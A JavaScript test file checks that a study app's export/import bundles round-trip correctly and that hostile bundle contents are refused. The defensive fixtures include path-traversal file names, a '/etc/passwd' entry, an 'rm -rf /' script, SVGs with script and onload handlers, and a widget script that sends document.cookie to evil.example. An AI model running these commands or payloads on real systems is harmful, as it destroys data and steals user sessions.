// 导出和导入：导出来的包放进另一个学习文件夹，数据原样回来；不该进来的东西进不来。
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { Store } from '../server/store.js';
import { exportBundle, importBundle, BUNDLE_FORMAT } from '../server/bundle.js';
import { normalizeLesson } from '../server/lesson.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const SVG = '<svg viewBox="0 0 100 40"><rect class="box" x="1" y="1" width="20" height="10"/><text class="t" x="5" y="30">a</text></svg>';
const WIDGET = '<div id="x">0</div><script>document.getElementById("x").textContent = "1";</script>';
const tmp = t => { const d = fs.mkdtempSync(path.join(os.tmpdir(), 'folo-bundle-')); t.after(() => fs.rmSync(d, { recursive: true, force: true })); return d; };

// 和随学自己存下来的样子一致的数据（导入时每种文件都会按该有的样子检查）
const META = (id, over = {}) => ({ id, title: 'Set', status: 'finished', feedback: 'each', limitSec: 0, config: { mode: 'mixed', count: 1, scope: 'plan', picks: [], difficulty: 'auto', types: ['single'] }, total: 1, count: 1, answered: 1, createdAt: '2026-11-01T00:00:00.000Z', before: {}, ...over });
const QUESTION = (id, over = {}) => ({ id, type: 'single', stem: 'What is 1/2 + 1/2?', options: [{ key: 'A', text: '1' }, { key: 'B', text: '2' }], answer: ['A'], kpIds: ['kp1'], difficulty: 2, explanation: { summary: 'Two halves make a whole.' }, verified: false, source: null, ...over });
const LESSON = (kpId, blocks = [{ type: 'diagram', svg: SVG, caption: 'c' }, { type: 'widget', html: WIDGET, caption: 'Press it', fallback: 'One half.' }]) => ({ kpId, title: 'Halves', minutes: 3, sections: [{ kind: 'oneliner', text: 'A half is one of two equal parts.' }, { kind: 'concept', blocks }] });
const savedLesson = kpId => { const r = normalizeLesson(LESSON(kpId)); assert.deepEqual(r.errors, []); return { ...r.lesson, version: 1, generatedAt: '2026-11-02T00:00:00.000Z', words: 12 }; };

function seed(store, id = 'fractions', title = 'Fractions') {
  store.write(id, 'topic', { id, title, createdAt: '2026-11-01T00:00:00Z', language: 'en' });
  store.write(id, 'syllabus', { status: 'confirmed', chapters: [{ id: 'c1', title: 'Basics', points: [{ id: 'kp1', title: 'Halves' }, { id: 'kp2', title: 'Thirds' }] }] });
  store.writeMeta(id, 's1', META('s1'));
  store.writeQuestions(id, 's1', [QUESTION('q1')]);
  store.writeAnswers(id, 's1', { q1: { answeredAt: '2026-11-01T00:01:00.000Z', timeSpentSec: 5, response: ['A'], correct: true, score: 1 } });
  store.appendThread(id, 's1', 'q1', { role: 'user', text: 'why?' });
  store.appendAssistant(id, { role: 'agent', text: 'Welcome' });
  store.appendNote(id, 'kp1', 'Halves', '误区', 'mixes up numerator', '2026-11-02');
  store.writeLesson(id, 'kp1', savedLesson('kp1'));
  store.writeLessonState(id, { kp1: { status: 'ready' } });
}
const tree = (dir, base = dir) => fs.readdirSync(dir, { withFileTypes: true }).flatMap(d => (d.isDirectory() ? tree(path.join(dir, d.name), base) : [path.relative(base, path.join(dir, d.name))])).sort();

test('bundle: export then import into an empty folder brings everything back', t => {
  const a = new Store(tmp(t), fs), b = new Store(tmp(t), fs);
  seed(a);
  const bundle = JSON.parse(JSON.stringify(exportBundle(a)));
  assert.equal(bundle.format, BUNDLE_FORMAT);
  assert.deepEqual(bundle.topics, [{ id: 'fractions', title: 'Fractions' }]);
  assert.ok(!Object.keys(bundle.files).some(f => !f.startsWith('topics/fractions/')), 'only topic files are exported');
  const r = importBundle(b, bundle);
  assert.deepEqual(r, { imported: [{ id: 'fractions', title: 'Fractions', replaced: false }], skipped: [] });
  assert.deepEqual(tree(b.p('topics')), tree(a.p('topics')));
  assert.deepEqual(b.readSet('fractions', 's1'), a.readSet('fractions', 's1'));
  assert.deepEqual(b.readThread('fractions', 's1', 'q1'), [{ role: 'user', text: 'why?' }]);
  assert.deepEqual(b.readNotes('fractions', ['kp1']), a.readNotes('fractions', ['kp1']));
  assert.deepEqual(b.readLesson('fractions', 'kp1'), a.readLesson('fractions', 'kp1'), 'a clean lesson comes through unchanged');
  assert.equal(b.config().currentTopic, 'fractions');
  // 再导出一次，内容和第一次一样（除了时间）
  assert.deepEqual(exportBundle(b).files, exportBundle(a).files);
});

test('bundle: an existing topic with the same id goes to the trash first; other topics are left alone', t => {
  const a = new Store(tmp(t), fs), b = new Store(tmp(t), fs);
  seed(a);
  seed(b); seed(b, 'other', 'Other');
  b.write('fractions', 'syllabus', { status: 'draft', chapters: [] });
  b.saveConfig({ ...b.config(), currentTopic: 'other' });
  const r = importBundle(b, exportBundle(a));
  assert.equal(r.imported[0].replaced, true);
  assert.equal(b.read('fractions', 'syllabus').status, 'confirmed');
  assert.equal(b.read('other', 'topic').title, 'Other');
  assert.equal(b.config().currentTopic, 'other', 'the current topic is not changed when it still exists');
  const trash = fs.readdirSync(b.p('.trash'));
  assert.equal(trash.length, 1);
  assert.equal(JSON.parse(fs.readFileSync(b.p('.trash', trash[0], 'syllabus.json'), 'utf8')).status, 'draft', 'the replaced copy is recoverable');
});

test('bundle: files that do not belong, unsafe drawings and widgets are refused', t => {
  const a = new Store(tmp(t), fs), b = new Store(tmp(t), fs);
  seed(a);
  const bundle = exportBundle(a);
  const lesson = (kp, x) => JSON.stringify(LESSON(kp, [x]));
  Object.assign(bundle.files, {
    '../escape.json': '{}', 'topics/fractions/../../escape.json': '{}', '/etc/passwd': 'x', 'folo.json': '{"port":1}', '.folo/account.json': '{"limitUsd":999}',
    'topics/fractions/run.sh': 'rm -rf /', 'topics/fractions/broken.json': '{not json', 'topics/fractions/mastery.json': '{not json',
    'topics/fractions/big.json': JSON.stringify('x'.repeat(2_000_000)), 'topics/fractions/notes/big.md': 'x'.repeat(2_000_000),
    'topics/fractions/lessons/evil1.json': lesson('evil1', { type: 'diagram', caption: 'c', svg: '<svg viewBox="0 0 1 1"><script>alert(1)</script></svg>' }),
    'topics/fractions/lessons/evil2.json': lesson('evil2', { type: 'diagram', caption: 'c', svg: '<svg viewBox="0 0 9 9" onload="x()"><rect width="1" height="1"/></svg>' }),
    'topics/fractions/lessons/evil3.json': lesson('evil3', { type: 'widget', caption: 'c', fallback: 'f', html: '<script>fetch("https://evil.example/" + document.cookie)</script>' }),
    'topics/fractions/lessons/evil4.json': JSON.stringify({ kpId: 'k', sections: [{ steps: [{ svg: '<svg viewBox="0 0 9 9"><foreignObject><b>x</b></foreignObject></svg>' }] }] }),
    'topics/ghost/sets/s1/meta.json': '{}',
  });
  const r = importBundle(b, bundle);
  assert.equal(r.imported.length, 1);
  const skipped = r.skipped.map(x => x.path).sort();
  assert.deepEqual(skipped, ['../escape.json', '.folo/account.json', '/etc/passwd', 'folo.json', 'topics/fractions/../../escape.json', 'topics/fractions/big.json', 'topics/fractions/broken.json',
    'topics/fractions/lessons/evil1.json', 'topics/fractions/lessons/evil2.json', 'topics/fractions/lessons/evil3.json', 'topics/fractions/lessons/evil4.json', 'topics/fractions/mastery.json', 'topics/fractions/notes/big.md', 'topics/fractions/run.sh', 'topics/ghost'].sort());
  const why = Object.fromEntries(r.skipped.map(x => [x.path, x.reason]));
  assert.equal(why['topics/fractions/broken.json'], 'unexpected path', 'a file name the app never writes is refused before it is even read');
  assert.equal(why['topics/fractions/mastery.json'], 'not valid JSON');
  assert.match(why['topics/fractions/notes/big.md'], /too large/);
  assert.match(why['topics/fractions/lessons/evil1.json'], /lesson rejected.*<script> is not allowed/);
  assert.match(why['topics/fractions/lessons/evil3.json'], /lesson rejected.*fetch/);
  assert.ok(!fs.existsSync(path.join(b.root, '..', 'escape.json')) && !fs.existsSync(b.p('escape.json')));
  assert.equal(b.config().port, 4317, 'workspace settings are never imported');
  assert.deepEqual(fs.readdirSync(b.p('topics', 'fractions', 'lessons')).sort(), ['_state.json', 'kp1.json']);
  assert.ok(!fs.existsSync(b.p('topics', 'ghost')));

  for (const bad of [null, {}, { format: 'x' }, { format: BUNDLE_FORMAT, version: 99, files: { a: 'b' } }, { format: BUNDLE_FORMAT, version: 1, files: {} }, { format: BUNDLE_FORMAT, version: 1, files: { 'topics/x/topic.json': '{}' } }]) {
    assert.throws(() => importBundle(b, bad));
  }
});

test('bundle: things that were waiting for Claude become retryable instead of hanging', t => {
  const a = new Store(tmp(t), fs), b = new Store(tmp(t), fs);
  seed(a);
  a.write('fractions', 'topic', { ...a.read('fractions', 'topic'), placement: 'pending' });
  a.writeMeta('fractions', 's2', META('s2', { status: 'generating', total: 5 }));
  a.writeMeta('fractions', 's3', META('s3', { status: 'generating', total: 5 }));
  a.writeQuestions('fractions', 's3', [QUESTION('q1'), QUESTION('q2')]);
  a.writeLessonState('fractions', { kp1: { status: 'generating' }, kp2: { status: 'generating' }, kp3: { status: 'ready', readVersion: 1 } });
  importBundle(b, exportBundle(a));
  assert.equal(b.readMeta('fractions', 's2').status, 'failed');
  assert.deepEqual([b.readMeta('fractions', 's3').status, b.readMeta('fractions', 's3').total], ['ready', 2]);
  assert.deepEqual(b.readLessonState('fractions'), { kp1: { status: 'ready' }, kp2: { status: 'failed' }, kp3: { status: 'ready', readVersion: 1 } });
  assert.equal(b.read('fractions', 'topic').placement, undefined);
});

test('bundle: folo export and folo import move a study folder from the command line', t => {
  const from = tmp(t), to = tmp(t), file = path.join(tmp(t), 'out.json');
  seed(new Store(from, fs));
  new Store(to, fs);
  const folo = (...args) => execFileSync(process.execPath, [path.join(HERE, '..', 'bin', 'folo.js'), ...args], { encoding: 'utf8', env: { ...process.env, FOLO_CONFIG: path.join(to, 'none.json') } });
  assert.match(folo('export', file, '--workspace', from), /Exported 1 topic/);
  assert.match(folo('import', file, '--workspace', to), /Fractions/);
  assert.deepEqual(tree(path.join(to, 'topics')), tree(path.join(from, 'topics')));
  assert.throws(() => folo('import', path.join(from, 'folo.json'), '--workspace', to), /不是随学的导出文件/);
});

test('bundle: the local page service exports and imports over HTTP, and refuses while Claude has work queued', async t => {
  const { App } = await import('../server/core.js');
  const { createHttpServer } = await import('../server/http.js');
  const up = async () => {
    const app = new App(tmp(t), { demo: true });
    const srv = createHttpServer(app);
    await new Promise(r => srv.listen(0, '127.0.0.1', r));
    t.after(() => { clearInterval(app._ticker); srv.close(); });
    return { app, url: `http://127.0.0.1:${srv.address().port}` };
  };
  const a = await up(), b = await up();
  seed(a.app.store);
  const res = await fetch(a.url + '/api/export');
  assert.match(res.headers.get('content-disposition'), /attachment; filename="folo-export-\d{4}-\d\d-\d\d\.json"/);
  const text = await res.text();
  assert.deepEqual(JSON.parse(text).topics, [{ id: 'fractions', title: 'Fractions' }]);
  const post = (url, body, headers = {}) => fetch(url + '/api/import', { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body }).then(async r => ({ status: r.status, ...(await r.json()) }));

  assert.equal((await post(b.url, text, { origin: 'https://evil.example' })).status, 403, 'other websites cannot import');
  assert.equal((await post(b.url, '{"hello":1}')).error, '这不是随学的导出文件');
  assert.equal((await post(b.url, 'not json')).error, '这不是随学的导出文件');

  b.app.events.push({ id: 'e1', type: 'chat.message', status: 'pending', payload: {} });
  assert.match((await post(b.url, text)).error, /正在处理请求/);
  b.app.events.length = 0;

  const rev = b.app.rev;
  const r = await post(b.url, text);
  assert.equal(r.ok, true);
  assert.deepEqual(r.result.imported, [{ id: 'fractions', title: 'Fractions', replaced: false }]);
  assert.equal(r.state.topic.title, 'Fractions', 'the page gets the new state back');
  assert.ok(b.app.rev > rev, 'other open pages are told to refresh');
  assert.deepEqual(tree(b.app.store.p('topics')), tree(a.app.store.p('topics')));
});

test('bundle: a topic built through the app itself (every kind of file it writes) survives export and import unchanged', async t => {
  const { App } = await import('../server/core.js');
  const mk = () => { const app = new App(tmp(t), { demo: true }); t.after(() => clearInterval(app._ticker)); return app; };
  const a = mk();
  const Q = (over = {}) => ({ type: 'single', stem: '1 + 1 = ?', options: ['1', '2', '3'], answer: 'B', difficulty: 1, explanation: { summary: 'Two.', options: { A: 'no', B: 'yes' }, example: 'e', tip: 't' }, hint: 'h', ...over });

  // 按日程的主题：规划 → 一组四种题型的练习 → 判分、分析、报错修题、两种对话、笔记 → 讲义 → 交卷 → 错题重练 → 改知识点树
  a.createTopic({ title: 'Python 入门', goal: 'data analysis', pace: 'scheduled' });
  a.toolSaveSyllabus({ chapters: [{ title: 'Basics', points: [{ title: 'Variables', summary: 'names for values' }, { id: 'basics.lists', title: 'Lists' }, 'Loops'] }, { title: '函数', points: ['def'] }] });
  a.confirmSyllabus();
  a.toolSavePlan({ pace: 'scheduled', mode: 'deadline', days: 5, profile: { level: 'beginner', minutesPerDay: 20, likes: ['examples'] } });
  a.confirmPlan();
  const kp = a.store.read('python', 'syllabus').chapters.flatMap(c => c.points.map(p => p.id));
  const { setId } = a.createSet({ count: 4, difficulty: 'hard', scope: 'pick', picks: [kp[0], kp[1]], types: ['single', 'multiple', 'truefalse', 'short'] });
  const added = a.toolAddQuestions({ setId, questions: [
    Q({ kpIds: [kp[0]], code: 'print(1 + 1)' }), Q({ type: 'multiple', answer: ['A', 'C'], kpIds: [kp[0], kp[1]], verified: true }),
    Q({ type: 'truefalse', answer: true, kpIds: [kp[1]] }), Q({ type: 'short', reference: 'ref', rubric: ['one', 'two'], kpIds: [kp[1]] }),
  ] });
  assert.equal(added.added, 4);
  a.setTimer({ setId, minutes: 5 });
  a.answer({ setId, qid: 'q01', response: 'A', timeSpentSec: 3 });
  a.answer({ setId, qid: 'q02', response: ['A', 'C'], timeSpentSec: 4 });
  a.answer({ setId, qid: 'q03', response: 'B' });
  a.answer({ setId, qid: 'q04', response: 'my short answer' });
  a.toolSaveGrading({ setId, qid: 'q04', score: 0.5, rubricHits: [true, false], comment: 'half' });
  a.explain({ setId, qid: 'q01' });
  a.toolSaveFeedback({ setId, qid: 'q01', text: 'you added wrong' });
  a.dispute({ setId, qid: 'q01', reason: 'is B really right?' });
  a.toolFixQuestion({ setId, qid: 'q01', note: 'fixed', patch: { answer: 'A' } });
  a.chat({ text: 'hello' });
  a.toolPostMessage({ text: 'hi' });
  a.chat({ scope: 'question', setId, qid: 'q02', text: 'why?' });
  a.toolPostMessage({ scope: 'question', setId, qid: 'q02', text: 'because' });
  a.toolAppendNote({ kpId: kp[0], text: 'mixes up = and ==' });
  a.requestLesson({ kpId: kp[0] });
  const saved = a.toolSaveLesson({ kpId: kp[0], title: 'Variables', minutes: 4, sections: [
    { kind: 'oneliner', text: 'A variable is a name.', why: 'so you can reuse values' },
    { kind: 'concept', blocks: [{ type: 'text', text: 'Names point at values.' }, { type: 'code', code: 'a = 1', lang: 'python', caption: 'assign' }, { type: 'table', head: ['x', 'y'], rows: [['1', '2']] },
      { type: 'diagram', svg: SVG, caption: 'a box' }, { type: 'diagram', compare: { left: { title: 'L', code: 'a = 1', lang: 'python' }, right: { title: 'R', points: ['p1', 'p2'] } }, caption: 'two ways' },
      { type: 'widget', html: WIDGET, caption: 'Press it', fallback: 'It counts.' }] },
    { kind: 'walkthrough', code: 'a = 1\nb = a + 1', lang: 'python', steps: [{ lines: [1], text: 'bind a', svg: SVG }, { lines: [2], text: 'bind b' }], verified: true, output: '2', predict: true },
    { kind: 'foryou', blocks: [{ type: 'callout', tone: 'tip', text: 'Like labels on jars.' }] },
    { kind: 'pitfalls', items: [{ think: 'a copies b', actually: 'a names the same value' }, { think: '= compares', actually: '= assigns', yours: true }] },
    { kind: 'cheatsheet', rows: [['assign', 'a = 1']] },
    { kind: 'check', items: [{ q: 'What does = do?', options: ['compare', 'assign'], answer: 1, why: 'It binds a name.' }] },
  ] });
  assert.deepEqual(saved.errors, undefined);
  a.markLessonRead({ kpId: kp[0] });
  a.reportWidgetError({ kpId: kp[0], message: 'x is not defined' });
  a.requestLesson({ kpId: kp[1] });
  a.toolCompleteEvent({ eventId: a.events.find(e => e.type === 'lesson.generate' && e.payload.kpId === kp[1]).id, ok: false, error: 'could not write it' });
  a.finishSet({ setId });
  const again = a.createSet({ mode: 'wrong' }).setId;
  a.answer({ setId: again, qid: 'q01', response: 'A' });
  a.editSyllabus({ op: 'addPoint', chapterId: 'basics', title: 'Types' });
  a.archiveTopic({ archived: true });
  // 自定进度的主题
  a.createTopic({ title: 'Self paced', pace: 'self' });
  a.toolSaveSyllabus({ chapters: [{ title: 'One', points: ['a', 'b', 'c'] }] });
  a.toolSavePlan({ pace: 'self', profile: {} });
  a.setPerSession({ n: 3 });

  const bundle = JSON.parse(JSON.stringify(a.exportData()));
  const kinds = new Set(Object.keys(bundle.files).map(f => f.split('/').slice(2).map((s, i, all) => (i === all.length - 1 ? s.replace(/^.*\./, '*.') : i === 1 ? '*' : s)).join('/')));
  for (const k of ['*.json', 'sets/*/*.json', 'sets/*/threads/*.jsonl', 'chat/*.jsonl', 'lessons/*.json', 'notes/*.md']) assert.ok(kinds.has(k), `the export has ${k}`);
  for (const name of ['topic', 'syllabus', 'plan', 'mastery', 'progress', 'wrongbook']) assert.ok(bundle.files[`topics/python/${name}.json`], `${name}.json was written`);

  const b = mk();
  const r = b.importData(bundle);
  assert.deepEqual(r.skipped, [], 'nothing the app wrote is refused');
  assert.deepEqual(r.imported.map(x => x.id).sort(), ['python', 'self-paced']);
  assert.deepEqual(exportBundle(b.store).files, bundle.files, 'every file comes back byte for byte');
  b.selectTopic({ id: 'self-paced' });
  assert.equal(b.state().plan.perSession, 3);
  b.archiveTopic({ id: 'python', archived: false });
  const st = b.state(setId, kp[0]);
  assert.equal(st.set.questions.length, 4);
  assert.equal(st.lesson.sections.length, 7);
});
